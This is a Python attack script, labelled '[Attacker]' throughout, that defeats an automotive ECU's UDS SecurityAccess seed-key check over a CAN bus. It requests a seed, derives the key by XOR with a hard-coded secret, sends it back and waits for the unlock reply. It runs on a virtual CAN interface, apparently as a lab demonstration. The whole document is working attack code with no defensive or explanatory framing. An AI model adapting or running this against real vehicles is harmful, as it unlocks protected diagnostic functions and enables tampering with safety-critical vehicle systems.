#!/usr/bin/env python3
import can
import struct
import time

ECU_TX = 0x7E8
ECU_RX = 0x7DF
SECRET_KEY = 0xA5A5A5A5

bus = can.interface.Bus(channel='vcan0', interface='socketcan')
print("[Attacker] Connected to CAN bus")

def wait_for_seed(timeout=5):
    start = time.time()
    while time.time() - start < timeout:
        msg = bus.recv()
        if msg.arbitration_id == ECU_TX and msg.data[0] == 0x67 and msg.data[1] == 0x01:
            seed = struct.unpack(">I", bytes(msg.data[2:6]))[0]
            print(f"[Attacker] ← Seed: {seed:08X}")
            return seed
    raise TimeoutError("[Attacker] No seed received!")

# Step 1: Request Seed
print("[Attacker] → Requesting Seed")
bus.send(can.Message(arbitration_id=ECU_RX, data=[0x02, 0x27, 0x01, 0, 0, 0, 0, 0]))

seed = wait_for_seed()

# Step 2: Calculate Key
key = seed ^ SECRET_KEY
print(f"[Attacker] → Key: {key:08X}")

key_bytes = list(struct.pack(">I", key))

# Step 3: Send Key
print("[Attacker] → Sending Key")
bus.send(can.Message(arbitration_id=ECU_RX,
                      data=[0x06, 0x27, 0x02] + key_bytes + [0]))

while True:
    msg = bus.recv()
    if msg.arbitration_id == ECU_TX and msg.data[0] == 0x67 and msg.data[1] == 0x02:
        print("🎉 [Attacker] ECU Unlock Success!")
        break
